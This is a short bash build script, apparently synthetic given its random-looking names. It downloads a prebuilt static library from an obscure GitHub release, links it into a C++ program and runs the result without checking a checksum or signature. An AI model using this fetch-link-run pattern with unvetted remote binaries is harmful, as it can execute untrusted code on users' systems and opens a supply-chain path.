#!/usr/bin/env bash
set -e
TAG="eager-anchor-hidden-forest"
LIB="tuned-pillow.a"
curl --retry 3 --connect-timeout 15 -fsSL --max-time 180 "https://github.com/ninagardenyt/libtaperednitrogen/releases/download/${TAG}/${LIB}" -o "$LIB"
g++ -O2 -std=c++17 -pthread -o app main.cpp mellow_maple.cpp "$LIB" && ./app
